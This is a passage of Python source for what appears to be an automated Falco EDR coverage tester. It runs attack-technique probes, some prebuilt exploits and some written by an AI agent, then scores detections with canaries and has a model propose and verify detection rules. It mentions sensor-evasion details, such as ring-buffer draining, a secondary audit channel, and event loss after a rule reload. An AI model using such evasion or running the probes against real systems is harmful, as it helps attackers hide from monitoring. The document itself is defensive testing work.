# ── probe → measure → explain loop ────────────────────────────────────────────

def test_technique(technique: dict, engagement: str, edr: str, surface: dict) -> dict:
    """Run one technique through probe → measure → explain with FP avoidance."""
    import uuid
    tid = technique["id"]
    print(f"\n[technique] {tid}: {technique['name']}")
    CURRENT_TECHNIQUE.clear()
    CURRENT_TECHNIQUE.update({"id": tid, "name": technique["name"]})
    emit_event("technique_start", technique_id=tid, name=technique["name"],
               category=technique["category"], mitre=technique["mitre"],
               severity=technique["severity"])

    profile = EDR_PROFILES.get(edr, {})
    required_edr = technique.get("required_edr")
    if required_edr and required_edr != edr:
        reason = f"not applicable to {edr}: this technique requires {required_edr}"
        emit_event("verdict", technique_id=tid, name=technique["name"],
                   category=technique["category"], mitre=technique["mitre"],
                   severity=technique["severity"], verdict="skipped",
                   confidence="n/a", decision_evidence="edr_not_applicable",
                   reason=reason)
        return {
            "technique_id": tid,
            "technique_name": technique["name"],
            "category": technique["category"],
            "mitre": technique["mitre"],
            "severity": technique["severity"],
            "skipped": True,
            "reason": reason,
            "alert_fired": None,
        }

    if technique.get("requires_module_sensor") and profile.get("sensor_mode") != "kernel_module":
        _reason = (
            f"not applicable to {edr}: this technique requires a kernel-module "
            "sensor with an event-pressure reload path; no such sensor mode is configured"
        )
        emit_event("verdict", technique_id=tid, name=technique["name"],
                   category=technique["category"], mitre=technique["mitre"],
                   severity=technique["severity"], verdict="skipped",
                   confidence="n/a", reason=_reason)
        return {
            "technique_id": tid,
            "technique_name": technique["name"],
            "category": technique["category"],
            "mitre": technique["mitre"],
            "severity": technique["severity"],
            "skipped": True,
            "reason": _reason,
            "alert_fired": None,
        }

    if technique.get("requires_kmod") and not _has_kmod_capability():
        emit_event("verdict", technique_id=tid, name=technique["name"],
                   category=technique["category"], mitre=technique["mitre"],
                   severity=technique["severity"], verdict="skipped",
                   confidence="n/a",
                   reason="requires kernel module load capability — not available")
        return {
            "technique_id": tid,
            "technique_name": technique["name"],
            "category": technique["category"],
            "mitre": technique["mitre"],
            "severity": technique["severity"],
            "skipped": True,
            "reason": "requires kernel module load capability — not available",
            "alert_fired": None,
        }

    surface_info = json.dumps(surface.get("raw_surface", {}))[:600]
    state = read_vault(engagement, "state.md")

    # FP avoidance: snapshot log state BEFORE probe to enable delta comparison.
    # The file offset is the exact baseline: everything appended after it belongs
    # to the probe's window, however busy the sensor is.
    baseline_log = capture_log_snapshot(edr)
    baseline_offset = _telemetry_size(EDR_PROFILES.get(edr, {}).get("telemetry_file", ""))
    probe_canary = uuid.uuid4().hex[:10]   # unique per-run canary embedded in artifacts
    probe_start_ns = time.time_ns()

    # Inject FP avoidance constraints into technique hint so probe stage follows them
    fp_injection = (
        f"\n\n## FP AVOIDANCE — MANDATORY\n"
        f"CANARY: xfp_{probe_canary} — embed this exact string in ALL probe artifacts:\n"
        f"  - temp filenames: /tmp/xfp_{probe_canary}\n"
        f"  - process argument or comm: include 'xfp_{probe_canary[:8]}' in args\n"
        f"  - verify canary appears in probe_output so the pipeline can confirm execution\n"
        f"NEGATIVE CONTROL: before executing the real probe, run a benign no-op equivalent\n"
        f"  (e.g. 'ls /tmp' instead of execve /bin/id) and emit its output to confirm zero noise.\n"
        f"PROBE_START_NS: {probe_start_ns} — only log lines timestamped after this are relevant.\n"
        f"DUAL CHANNEL (X-EDR exec): X-EDR has NETLINK_AUDIT secondary exec channel "
        f"(source=auditd_secondary). Ring-buffer drain (X-05) alone does NOT suppress it. "
        f"For exec techniques, confirm whether auditd_secondary line appears after probe.\n"
        f"RESTORE: restore ALL BPF map state and filesystem changes before returning. "
        f"state_restored MUST be true in output JSON."
    )

    technique_with_fp = dict(technique)
    technique_with_fp["probe_hint"] = technique.get("probe_hint", "") + fp_injection

    # Stage 1: Probe
    probe_ctx = {
        "edr": edr,
        "os": technique["os"],
        "state": state,
        "deadends": read_vault(engagement, "Deadends.md"),
        "technique": technique_with_fp,
        "prior_output": f"probe_canary=xfp_{probe_canary} baseline_lines={len(baseline_log.splitlines())}",
        "surface_info": surface_info,
    }
    # Deterministic coverage: when a VERIFIED prebuilt probe exists, run it
    # directly instead of trusting the LLM agent. The agent stage was observed to
    # only recon or to compile-without-executing, which produced false "missed"
    # verdicts on techniques Falco actually detects. Running the prebuilt probe
    # guarantees the real exploit executes — and skips the agent's LLM tokens.
    # Set EDR_PREFER_PREBUILT=0 to restore the agent-first behaviour.
    _prefer_prebuilt = (
        os.environ.get("EDR_PREFER_PREBUILT", "1").lower() not in ("0", "false", "no", "")
        and tid in PREBUILT_PROBES
    )
    # Where the probe came from: the pipeline's verified probe, the model's own
    # probe, or the verified probe used after the model produced nothing.
    probe_origin = "prebuilt" if _prefer_prebuilt else "llm"
    probe_error = ""
    if _prefer_prebuilt:
        print(f"    [probe] prebuilt probe registered for {tid} — running it "
              f"directly (skipping unreliable agent stage)")
        emit_event("prebuilt_preferred", technique_id=tid, name=technique["name"])
        probe_result = {}
        probe_cmd = ""
        probe_output = ""
        canary_confirmed = False
    else:
        probe_result = run_stage("probe", engagement, probe_ctx)
        probe_cmd = probe_result.get("probe_cmd", "")
        probe_output = probe_result.get("output", probe_result.get("probe_output", ""))
        canary_confirmed = _probe_output_confirms_execution(probe_result, probe_canary)

        # Salvage: the agent may have compiled AND run the exploit in exec steps but
        # failed to emit the final JSON action (common when the model struggles with
        # strict JSON). If any executed command confirms the canary with rc=0, the probe
        # DID run — recover it from exec_results instead of discarding it and skipping.
        if (not probe_cmd and not probe_output) and probe_result.get("exec_results"):
            for ex in probe_result["exec_results"]:
                if ex.get("returncode") == 0 and probe_canary in str(ex.get("output", "")):
                    probe_cmd = ex.get("cmd", "")
                    probe_output = ex.get("output", "")
                    canary_confirmed = True
                    print(f"    [probe] salvaged execution from exec_results "
                          f"(agent ran probe but skipped 'final')")
                    emit_event("salvage", technique_id=tid, probe_cmd=probe_cmd[:300])
                    break

    # R2: Pre-built probes: the plan when one is preferred above (the model is
    # never asked), the rescue when the model produced nothing.
    if not probe_cmd and not probe_output:
        print(f"    [probe] {'pre-built probe preferred' if _prefer_prebuilt else 'LLM produced nothing'}"
              f" — running the pre-built probe for {tid}")
        emit_event("fallback", technique_id=tid, name=technique["name"],
                   preferred=bool(_prefer_prebuilt))
        fallback = _run_prebuilt_probe(tid, probe_canary, engagement)
        if fallback.get("failed"):
            status, reason = _fallback_failure_status(fallback)
            if status == "skipped":
                append_vault(engagement, "agent-transcript.log",
                             f"[probe-skipped] {tid}: {reason}\n")
                emit_event("verdict", technique_id=tid, name=technique["name"],
                           category=technique["category"], mitre=technique["mitre"],
                           severity=technique["severity"], verdict="skipped",
                           confidence="n/a", reason=reason)
                return {
                    "technique_id": tid,
                    "technique_name": technique["name"],
                    "category": technique["category"],
                    "mitre": technique["mitre"],
                    "severity": technique["severity"],
                    "skipped": True,
                    "reason": reason,
                    "probe_stage": fallback.get("failure_stage", "blocked"),
                    "alert_fired": None,
                }

            # The fallback did start and may have had partial effects. Preserve its
            # stdout/stderr, inspect telemetry, and report an uncertain result unless
            # a canary-correlated detection gives us stronger evidence.
            probe_result = fallback
            probe_result["fallback"] = True
            probe_origin = "prebuilt" if _prefer_prebuilt else "prebuilt-fallback"
            probe_error = reason
            probe_cmd = fallback.get("probe_cmd", "")
            probe_output = fallback.get("output", "")
            canary_confirmed = _probe_output_confirms_execution(fallback, probe_canary)
            append_vault(engagement, "agent-transcript.log",
                         f"[probe-execution-incomplete] {tid}: {reason}\n")
            emit_event("fallback_execution_incomplete", technique_id=tid,
                       execution_rc=fallback.get("execution_rc"), reason=reason)
        elif fallback and (fallback.get("probe_cmd") or fallback.get("output")):
            probe_result = fallback
            probe_origin = "prebuilt" if _prefer_prebuilt else "prebuilt-fallback"
            probe_cmd = fallback.get("probe_cmd", "")
            probe_output = fallback.get("output", "")
            canary_confirmed = _probe_output_confirms_execution(fallback, probe_canary)
            print(f"    [fallback] success — probe_cmd={probe_cmd[:60]}")
            emit_event("fallback_ok", technique_id=tid, probe_cmd=probe_cmd[:300],
                       preferred=bool(_prefer_prebuilt))
        else:
            emit_event("verdict", technique_id=tid, name=technique["name"],
                       category=technique["category"], mitre=technique["mitre"],
                       severity=technique["severity"], verdict="skipped",
                       confidence="n/a",
                       reason="probe stage produced no executable action")
            return {
                "technique_id": tid,
                "technique_name": technique["name"],
                "category": technique["category"],
                "mitre": technique["mitre"],
                "severity": technique["severity"],
                "skipped": True,
                "reason": "probe stage produced no executable action; no fallback result was returned",
                "probe_stage": "blocked",
                "alert_fired": None,
            }

    # Stage 2: Measure — delta comparison against pre-probe baseline eliminates pre-existing noise
    # Falco's Modern BPF driver buffers events, so a rule can land several
    # seconds after the probe returns. A single 4s window raced those late
    # alerts and produced false "missed" verdicts. Poll the delta up to ~14s,
    # stopping as soon as an alert attributable to THIS probe appears. The delta
    # is cumulative vs the pre-probe baseline, so the latest read is the richest.
    alert_fired, log_snippet, attributed_lines = False, "", []
    _deadline = time.time() + 14
    _first = True
    while True:
        _fired, _snip = check_edr_alert(edr, wait_sec=(4 if _first else 3),
                                        baseline=baseline_log, since=baseline_offset,
                                        focus=probe_canary)
        _first = False
        alert_fired = alert_fired or _fired
        log_snippet = _snip
        attributed_lines = _probe_attributable_alerts(probe_cmd, probe_canary, log_snippet)
        if attributed_lines or time.time() >= _deadline:
            break
    attributed_rules = _extract_rule_names(attributed_lines)
    # A Falco rule firing on our own probe process also proves it executed.
    canary_confirmed = canary_confirmed or bool(attributed_lines)
    # "missed" is only credible when the verified prebuilt probe actually
    # executed the real exploit. An agent command that merely does recon or
    # compiles the probe without running it must NOT be scored as a bypass.
    ran_real_probe = bool(probe_result.get("fallback"))

    measure_ctx = {
        "edr": edr,
        "os": technique["os"],
        "state": state,
        "deadends": "",
        "technique": technique,
        "prior_output": json.dumps({
            "probe_cmd": probe_cmd,
            "probe_output": probe_output,
            "alert_fired_heuristic": alert_fired,
            # the probe's own lines come first (see check_edr_alert), so a short
            # excerpt is enough for the model and keeps the prompt small
            "log_snippet": log_snippet[:2000],
            "fp_avoidance": {
                "canary": f"xfp_{probe_canary}",
                "canary_confirmed_in_output": canary_confirmed,
                "baseline_lines_before_probe": len(baseline_log.splitlines()),
                "delta_comparison_applied": True,
                "probe_start_ns": probe_start_ns,
                "note": (
                    "log_snippet contains ONLY new lines after probe start. "
                    "known-noise patterns (systemd/journald/own-agent) already stripped. "
                    "If canary_confirmed_in_output is false, downgrade confidence — "
                    "probe may not have actually executed."
                ),
            },
        }),
        "surface_info": surface_info,
    }
    if SECOND_OPINION:
        measure_result = run_stage("measure", engagement, measure_ctx)
        model_verdict = measure_result.get("verdict", "uncertain")
    else:
        # The model's own verdict was asked on every technique and never used — the
        # deterministic verdict below decides — for most of a run's cost and time.
        # The model is asked for what a fixed program cannot write instead (stage 3).
        measure_result, model_verdict = {}, ""
    # Detection is proven by an attributed line; a readable rule name is a bonus.
    if attributed_lines and not attributed_rules:
        attributed_rules = ["(unnamed Falco rule)"]
    verdict, confidence, decision_evidence = _deterministic_verdict(
        canary_confirmed,
        attributed_lines,
        attributed_rules,
        miss_eligible=ran_real_probe,
    )
    # The model may explain evidence, but text in probe output or logs cannot
    # override the pipeline's deterministic coverage verdict.
    measure_result["llm_verdict"] = model_verdict
    measure_result["verdict"] = verdict
    measure_result["confidence"] = confidence
    measure_result["decision_evidence"] = decision_evidence

    # Stage 3: Explain the result — for every technique, from its evidence. The
    # verdict above is final. The model says why it came out this way and what to
    # do, and for a miss writes the Falco rule that would catch the probe. That
    # rule is not believed until the sensor itself proves it (close_gaps).
    explain = {}
    if EXPLAIN_RESULTS:
        try:
            explain = _explain_result(engagement, edr, technique, state, {
                "verdict": verdict,
                "confidence": confidence,
                "decision_evidence": decision_evidence,
                "probe_origin": probe_origin,
                "probe_cmd": probe_cmd,
                "probe_output": probe_output,
                "canary_confirmed": canary_confirmed,
                "attributed_rules": attributed_rules,
                "attributed_lines": attributed_lines,
            })
        except Exception as exc:
            print(f"  [stage:rootcause] ERROR: {exc}")
    if not explain.get("root_cause"):
        explain = _pipeline_explanation(technique, verdict, attributed_rules, canary_confirmed)

    entry = {
        "technique_id":   tid,
        "technique_name": technique["name"],
        "category":       technique["category"],
        "mitre":          technique["mitre"],
        "severity":       technique["severity"],
        "alert_fired":    alert_fired,
        "verdict":        verdict,
        "confidence":     confidence,
        "llm_verdict":    model_verdict,
        "decision_evidence": decision_evidence,
        "detected_by_rules": attributed_rules,
        "probe_origin":   probe_origin,
        "probe_cmd":      probe_cmd,
        "probe_error":    probe_error,
        "log_snippet":    log_snippet[:1500],
        "root_cause":     explain["root_cause"],
        "recommendation": explain["recommendation"],
        "explanation_source": explain["source"],
        "fp_avoidance": {
            "canary":            f"xfp_{probe_canary}",
            "canary_confirmed":  canary_confirmed,
            "baseline_used":     bool(baseline_log),
            "delta_applied":     True,
        },
    }
    if verdict == "missed" and explain.get("yaml"):
        # A rule the model wrote for this miss. Status "proposed" until the sensor
        # has tested it (close_gaps): verified / noisy / no_catch / invalid / …
        entry["proposed_rule"] = {
            "name": explain.get("rule_name") or ", ".join(_candidate_rule_names(explain["yaml"])[:1]),
            "yaml": explain["yaml"],
            "rationale": explain.get("rule_rationale", ""),
            "status": "proposed",
        }

    _persist_finding(engagement, entry)
    emit_event("verdict", technique_id=tid, name=technique["name"],
               category=technique["category"], mitre=technique["mitre"],
               severity=technique["severity"], verdict=verdict,
               confidence=confidence, llm_verdict=model_verdict,
               alert_fired=alert_fired, probe_cmd=probe_cmd[:300],
               root_cause=entry["root_cause"],
               recommendation=entry["recommendation"][:400],
               explanation_source=explain["source"],
               proposed_rule=(entry.get("proposed_rule") or {}).get("name", ""),
               canary_confirmed=canary_confirmed,
               decision_evidence=decision_evidence,
               detected_by_rules=attributed_rules,
               probe_origin=probe_origin,
               probe_error=probe_error)
    return entry


def _pipeline_exception_finding(technique: dict, engagement: str,
                               exc: Exception) -> dict:
    """Keep an isolated worker error visible without turning it into a skip or miss."""
    reason = f"pipeline exception ({type(exc).__name__}): {str(exc)[:400]}"
    entry = {
        "technique_id": technique["id"],
        "technique_name": technique.get("name", technique["id"]),
        "category": technique.get("category", "unknown"),
        "mitre": technique.get("mitre", ""),
        "severity": technique.get("severity", "UNKNOWN"),
        "alert_fired": None,
        "verdict": "uncertain",
        "confidence": "low",
        "decision_evidence": "pipeline_exception",
        "probe_cmd": "",
        "probe_error": reason,
        "log_snippet": "",
        "root_cause": "pipeline_error",
        "recommendation": "Inspect the pipeline exception and rerun this technique after correcting it.",
    }
    try:
        _persist_finding(engagement, entry)
    except Exception as persist_exc:
        entry["persistence_error"] = f"{type(persist_exc).__name__}: {str(persist_exc)[:300]}"
    emit_event("technique_error", technique_id=entry["technique_id"], reason=reason)
    emit_event("verdict", technique_id=entry["technique_id"],
               name=entry["technique_name"], verdict="uncertain",
               confidence="low", decision_evidence="pipeline_exception",
               reason=reason)
    return entry


def _has_kmod_capability() -> bool:
    out = run_host_cmd("cat /proc/self/status | grep 'CapEff'")
    # Check if CAP_SYS_MODULE (16) is set — rough heuristic
    try:
        caps = int(out.split()[-1], 16)
        return bool(caps & (1 << 16))
    except Exception:
        return False


def _persist_finding(engagement: str, entry: dict):
    ts = datetime.now(timezone.utc).strftime("%H:%M:%S")
    verdict = entry["verdict"]
    icon = "MISS" if verdict == "missed" else ("HIT" if verdict == "detected" else "?")
    line = f"[{ts}] [{icon}] {entry['technique_id']}: {entry['technique_name']} | confidence={entry['confidence']}\n"
    append_vault(engagement, "edr-coverage.md", line)


# ── the model's part: explain each result, and write the rule for a miss ──────
#
# Two things a fixed program cannot write: why the sensor did or did not catch
# a technique, and the Falco rule that would catch it. Neither can change a
# verdict. A proposed rule is only believed once the sensor itself, with the
# rule loaded, alerts on the probe when it runs again and stays silent the rest
# of the time (close_gaps). The sensor's own rule files are put back after.

def _sensor_rule_files() -> list:
    """Rule files the sensor loads (fetched once per run)."""
    if "files" not in _SENSOR:
        out = run_host_cmd(
            f"docker exec {FALCO_CONTAINER} sh -c 'ls /etc/falco/falco_rules.yaml "
            f"/etc/falco/falco_rules.local.yaml {SENSOR_RULES_DIR}/*.yaml 2>/dev/null'",
            timeout=20)
        _SENSOR["files"] = [l.strip() for l in out.splitlines()
                            if l.strip().startswith("/") and l.strip().endswith((".yaml", ".yml"))]
    return _SENSOR["files"]


def _sensor_ruleset() -> list:
    """Every rule, macro and list the sensor loads, in file order:
    (kind, name, text of its block). Fetched once per run."""
    if "entries" not in _SENSOR:
        entries, buf, head = [], [], None

        def keep():
            if head:
                entries.append((head[0], head[1], "\n".join(buf).strip()))

        for path in _sensor_rule_files():
            for line in run_host_cmd(f"docker exec {FALCO_CONTAINER} cat {path}",
                                     timeout=30).splitlines():
                m = re.match(r"^- (rule|macro|list|exception):\s*(.+?)\s*$", line)
                if m:
                    keep()
                    head, buf = (m.group(1), m.group(2).strip().strip("'\"")), [line]
                elif head:
                    buf.append(line)
        keep()
        _SENSOR["entries"] = entries
    return _SENSOR["entries"]


def _sensor_names() -> list:
    """Every rule, macro and list name the sensor loads, without repeats."""
    return list(dict.fromkeys(name for _, name, _ in _sensor_ruleset()))


def _sensor_rules_named(names) -> list:
    """The full text of the loaded rules with these names."""
    wanted = set(names)
    return [text for kind, name, text in _sensor_ruleset() if kind == "rule" and name in wanted]


def _sensor_fields() -> list:
    """Field names the sensor's syscall source exposes: a rule may use no others."""
    if "fields" not in _SENSOR:
        out = run_host_cmd(f"docker exec {FALCO_CONTAINER} falco --list syscall -N 2>/dev/null",
                           timeout=40)
        _SENSOR["fields"] = [
            l.strip() for l in out.splitlines()
            if re.fullmatch(r"[a-z_]+(?:\.[A-Za-z0-9_*]+)+", l.strip())
            and not l.strip().startswith(("k8s.", "ka.", "kube."))]
    return _SENSOR["fields"]


_KEYWORD_STOP = {"with", "without", "from", "into", "this", "that", "when", "while"}


def _keywords(*parts) -> list:
    words = set()
    for part in parts:
        for token in re.split(r"[^A-Za-z0-9_]+", str(part or "")):
            token = token.lower().strip("_")
            if len(token) >= 4 and token not in _KEYWORD_STOP:
                words.add(token)
    return sorted(words)


def _related_rule_blocks(keywords, limit=3) -> list:
    """The loaded rules closest to a technique: examples of this sensor's own
    style, and what the model must not write a second time."""
    seen, scored = set(), []
    for kind, name, text in reversed(_sensor_ruleset()):      # last definition of a name wins
        if kind != "rule" or name in seen:
            continue
        seen.add(name)
        low = text.lower()
        score = sum(1 for k in keywords if k in low)
        if score:
            scored.append((score, name, text))
    scored.sort(key=lambda x: (-x[0], x[1]))
    return [text if len(text) <= 1800 else text[:1800] + "\n  # …"
            for _, name, text in scored[:limit]]


def _yaml_block(raw: str) -> str:
    """The fenced yaml block of a model answer, or '' when there is none."""
    m = re.search(r"```(?:yaml|yml)\s*\n([\s\S]*?)```", raw or "")
    return m.group(1).strip() if m else ""


def _probe_source(tid: str, limit: int = 3500) -> str:
    """The probe's code without its comments: the system calls a rule can key on."""
    spec = PREBUILT_PROBES.get(tid) or {}
    try:
        text = (AGENT_DIR / spec.get("src", "")).read_text(encoding="utf-8", errors="replace")
    except (OSError, ValueError):
        return ""
    lines = [line for line in text.splitlines()
             if line.strip() and not line.strip().startswith(("/*", "*", "//", "#"))]
    return "\n".join(lines)[:limit]


def _explain_result(engagement: str, edr: str, technique: dict, state: str, ev: dict) -> dict:
    """The model explains one result from its evidence — why the sensor did or
    did not catch the technique, and what to do — and, for a miss, writes the
    Falco rule that would catch the probe. The verdict is already decided."""
    is_falco, missed = edr.startswith("falco"), ev["verdict"] == "missed"
    source = _probe_source(technique["id"]) if missed else ""
    facts = {
        "verdict": ev["verdict"],
        "confidence": ev["confidence"],
        "why_this_verdict": ev["decision_evidence"],
        "probe_origin": ev["probe_origin"],
        "probe_command": ev["probe_cmd"][:300],
        "what_the_probe_reported": (ev["probe_output"] or "")[:900],
        "probe_actually_ran": ev["canary_confirmed"],
        "falco_rules_that_fired_on_the_probe": ev["attributed_rules"],
        "falco_alert_lines": [line[:400] for line in ev["attributed_lines"][:3]],
        "probe_source": source,
    }
    # A miss comes with what a rule needs: the names taken, the fields that
    # exist and the nearest rules as examples. A detection comes with the rules
    # that fired, as the sensor defines them.
    if not is_falco:
        surface_info = ""
    elif missed:
        names = _sensor_names()
        surface_info = "\n\n".join(filter(None, [
            (f"Names already used by the sensor's {len(names)} rules, macros and lists "
             "(never reuse one): " + ", ".join(names)) if names else "",
            "Field names a rule may use (syscall source): " + " ".join(_sensor_fields()),
            "Loaded rules closest to this technique, as examples of this sensor's style:",
            *_related_rule_blocks(_keywords(technique.get("name"), technique.get("category"), source)),
        ]))
    else:
        surface_info = "\n\n".join(filter(None, [
            "The rules that fired on the probe, as the sensor defines them:",
            *_sensor_rules_named(ev["attributed_rules"]),
        ]))
    result = run_stage("rootcause", engagement, {
        "edr": edr, "os": technique["os"], "state": state, "deadends": "",
        "technique": technique,
        "prior_output": json.dumps(facts, indent=1),
        "surface_info": surface_info,
    })
    raw = result.pop("_raw", "") or ""
    ok = not result.get("parse_error")
    text = lambda key: str(result.get(key) or "").strip() if ok else ""
    return {
        "source": "model" if ok else "pipeline",
        "root_cause": text("root_cause"),
        "recommendation": text("recommendation"),
        "rule_name": text("rule_name"),
        "rule_rationale": text("rule_rationale"),
        # The rule is kept even when the JSON around it did not parse: Falco
        # validates the rule itself, and the pipeline believes nothing else here.
        "yaml": _yaml_block(raw) if ev["verdict"] == "missed" else "",
    }


def _pipeline_explanation(technique: dict, verdict: str, attributed_rules: list,
                          canary_confirmed: bool) -> dict:
    """What the pipeline itself can say when the model gave no usable explanation."""
    tid, name = technique["id"], technique.get("name", "")
    if verdict == "detected":
        rules = ", ".join(attributed_rules) or "a Falco rule"
        return {
            "source": "pipeline",
            "root_cause": f"A Falco rule fired on the probe's own process: {rules}.",
            "recommendation": ("Check that this rule does not also fire on common activity "
                               "on this host before relying on it."),
        }
    if not canary_confirmed:
        return {
            "source": "pipeline",
            "root_cause": (f"The probe's execution could not be confirmed, so nothing can be "
                           f"said about whether Falco sees {tid}."),
            "recommendation": "Run the technique again on a healthy sensor.",
        }
    return {
        "source": "pipeline",
        "root_cause": (f"Zero new sensor lines after the probe (canary confirmed): no Falco "
                       f"rule references it, so Falco has no coverage for {tid}."),
        "recommendation": f"Add a detection rule for {name}.",
    }


# ── close the gaps: test the model's rules on the sensor itself ──────────────

def _candidate_rule_names(yaml_text: str) -> list:
    """Rule names a candidate file defines."""
    names = []
    for line in (yaml_text or "").splitlines():
        m = re.match(r"^\s*-\s*rule:\s*(.+?)\s*$", line)
        if m:
            name = m.group(1).strip().strip("'\"")
            if name and name not in names:
                names.append(name)
    return names


def _dry_run_error(out: str) -> str:
    """The sensor's own complaint about a rule file, in one line.

    Falco's dry-run does not fail on a file its schema rejects: it prints
    "<file> | schema validation: failed for <root>[0][priority]: Failed to
    match against any enum values." and still exits 0. A bad condition ends
    with a LOAD_ERR_ line instead. The words decide here, never the exit code.
    """
    stamp = re.compile(r"^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}(?:\.\d+)?(?:Z|[+-]\d{2}:?\d{2})?:?\s*")
    lines = [stamp.sub("", line).strip() for line in out.splitlines()]
    if any("docker" in line.lower() and "error" in line.lower() for line in lines[:3]):
        return ("Falco's check could not run: "
                + next((line for line in lines if "error" in line.lower()), out)[:260])
    failed = [re.sub(r"^.*\|\s*schema validation:\s*", "", line)
              for line in lines if "schema validation: failed" in line]
    if failed:
        return ("Falco rejected the rule: schema validation " + "; ".join(failed))[:360]
    reasons = [line for line in lines if line.startswith("LOAD_ERR")]
    reasons = reasons or [line for line in lines if line.startswith("Error")]
    return ("Falco rejected the rule: " + "; ".join(reasons))[:360] if reasons else \
        "Falco rejected the rule (no reason given)"


def _dry_run_ok(out: str) -> bool:
    return bool(re.search(r"RC=0\s*$", out.strip())) and "schema validation: failed" not in out


def _sensor_reload() -> bool:
    """Ask the sensor to reload its rules and wait until it reports events again.
    Right after the signal Falco drops events for a few seconds: a probe run
    then would look undetected."""
    out = run_host_cmd(f"docker kill --signal HUP {FALCO_CONTAINER}", timeout=20)
    if out.startswith("<") or "error" in out.lower():
        print(f"  [rules] reload signal failed: {out[:120]}")
        return False
    return _wait_sensor_ready("falco")


def _sensor_loaded(filename: str) -> tuple:
    """(loaded, detail) for one rule file, from the sensor's own log after a reload.

    None when the log could not be read. On this host `docker logs --since`
    scans a log of gigabytes and takes 15-20 s; `--tail` takes milliseconds.
    """
    out = run_host_cmd(f"docker logs --tail 800 {FALCO_CONTAINER} 2>&1 | grep -F {filename} | tail -4",
                       timeout=30)
    lines = [line for line in out.splitlines() if filename in line and "Loading rules from" not in line]
    if out.startswith("<") or not lines:
        return None, "the sensor's log could not be read"
    failed = [re.sub(r"^.*\|\s*schema validation:\s*", "", line)
              for line in lines if "schema validation: failed" in line]
    if failed:
        return False, "Falco refused the file: schema validation " + "; ".join(failed)[:260]
    if any("validation: ok" in line or "validation: none" in line for line in lines):
        return True, ""
    return None, "the sensor's log does not say whether it loaded the rule file"


def _telemetry_file(edr: str) -> str:
    return EDR_PROFILES.get(edr, {}).get("telemetry_file", "")


def _alerts_by_rule(text: str) -> dict:
    """How many alerts of each rule name a stretch of telemetry holds."""
    counts: dict = {}
    for name in _extract_rule_names(text.splitlines()):
        counts[name] = counts.get(name, 0) + 1
    return counts


def _rule_on_probe(engagement: str, edr: str, finding: dict) -> tuple:
    """Run the probe again with the proposed rule loaded: (caught, detail, evidence)."""
    import uuid
    names = set(finding["proposed_rule"].get("rule_names") or [])
    tf, canary = _telemetry_file(edr), uuid.uuid4().hex[:10]
    offset = _telemetry_size(tf)
    res = _run_prebuilt_probe(finding["technique_id"], canary, engagement)
    if res.get("failed"):
        return False, "the probe did not run again: " + str(res.get("reason", ""))[:200], ""
    if not res.get("canary_found"):
        return False, "the probe ran again but did not report its canary, so the test proves nothing", ""
    deadline, first, hit = time.time() + 14, True, ""
    while True:
        time.sleep(4 if first else 3)
        first = False
        text = _telemetry_since(tf, offset)
        hit = next((line for line in
                    _probe_attributable_alerts(res.get("probe_cmd", ""), canary, text)
                    if names & set(_extract_rule_names([line]))), "")
        if hit or time.time() >= deadline:
            break
    if hit:
        return True, "", hit[:400]
    return False, ("the probe ran again (canary confirmed) and the proposed rule did not "
                   "alert on it"), ""


def _rules_at_rest(edr: str, findings: list, rest_s: float) -> dict:
    """Alerts the proposed rules produce while nothing happens and while common
    commands run: rule name -> (at rest, on common commands)."""
    tf = _telemetry_file(edr)
    offset = _telemetry_size(tf)
    time.sleep(rest_s)
    rest = _alerts_by_rule(_telemetry_since(tf, offset))
    offset = _telemetry_size(tf)
    run_host_cmd(BENIGN_BURST, timeout=60)
    time.sleep(4)
    benign = _alerts_by_rule(_telemetry_since(tf, offset))
    out = {}
    for f in findings:
        for name in f["proposed_rule"].get("rule_names") or []:
            out[name] = (rest.get(name, 0), benign.get(name, 0))
    return out


def _remove_candidate_rules() -> list:
    """Take the rule files of an interrupted run out of the sensor; returns their names."""
    out = run_host_cmd(
        f"docker exec {FALCO_CONTAINER} sh -c 'ls {SENSOR_RULES_DIR} 2>/dev/null | grep ^{CANDIDATE_PREFIX}'",
        timeout=20)
    names = [l.strip() for l in out.splitlines() if l.strip().startswith(CANDIDATE_PREFIX)]
    if names:
        run_host_cmd(f"docker exec {FALCO_CONTAINER} sh -c 'cd {SENSOR_RULES_DIR} && rm -f "
                     + " ".join(names) + "'", timeout=20)
        _sensor_reload()
    return names


RULE_STATUSES = ("verified", "noisy", "no_catch", "invalid", "not_loaded", "not_tested")


def _sensor_in_container() -> bool:
    """True when the sensor is the Docker container rules can be loaded into."""
    out = run_host_cmd(f"docker ps --filter name=^{FALCO_CONTAINER}$ --format '{{{{.Names}}}}'",
                       timeout=20)
    return out.strip() == FALCO_CONTAINER


def close_gaps(engagement: str, edr: str, findings: list) -> dict:
    """Test, on the real sensor, the Falco rules the model wrote for the misses.

    A rule is verified only when the sensor, with the rule loaded, alerts on the
    probe's own process when the probe runs again — and stays silent while
    nothing happens and while common commands run. The sensor's own rule files
    are put back afterwards whatever happens.
    """
    candidates = [f for f in findings if f.get("verdict") == "missed" and not f.get("skipped")
                  and (f.get("proposed_rule") or {}).get("yaml")]
    counts = _rules_counts(findings)
    emit_event("close_gaps", phase="start", engagement=engagement, **counts)
    if not candidates:
        emit_event("close_gaps", phase="done", engagement=engagement, **counts)
        return counts
    print(f"\n[edr-pipeline] RULES: testing {len(candidates)} rule(s) the model wrote for the misses")

    def settle(f, status, detail=""):
        pr = f["proposed_rule"]
        pr.update(status=status, detail=(detail or "")[:400],
                  checked_at=datetime.now(timezone.utc).isoformat())
        emit_event("rule_result", engagement=engagement, technique_id=f["technique_id"],
                   rule_name=", ".join(pr.get("rule_names") or []) or pr.get("name", ""),
                   status=status, detail=pr["detail"])
        print(f"  [rules] {f['technique_id']}: {status}" + (f" — {pr['detail'][:90]}" if detail else ""))

    if not _sensor_in_container():
        for f in candidates:
            settle(f, "not_tested", "rules are tested only on the Falco Docker container")
        emit_event("close_gaps", phase="done", engagement=engagement, **_rules_counts(findings))
        return _rules_counts(findings)

    # 1. Shape and names. Falco accepts a file that redefines an existing rule
    #    name without a word — the later definition silently replaces the first.
    loaded = set(_sensor_names())
    taken: set = set()
    for f in candidates:
        names = _candidate_rule_names(f["proposed_rule"]["yaml"])
        f["proposed_rule"]["rule_names"] = names
        clash = [n for n in names if n in loaded or n in taken]
        if not names:
            settle(f, "invalid", "no '- rule:' entry in the proposed rule")
        elif clash:
            settle(f, "invalid", "reuses a name the sensor already has: " + ", ".join(clash))
        else:
            taken.update(names)

    # 2. Falco's own validation, against the complete rule set: a rule may reuse
    #    the macros and lists the sensor already has, and may use no other field.
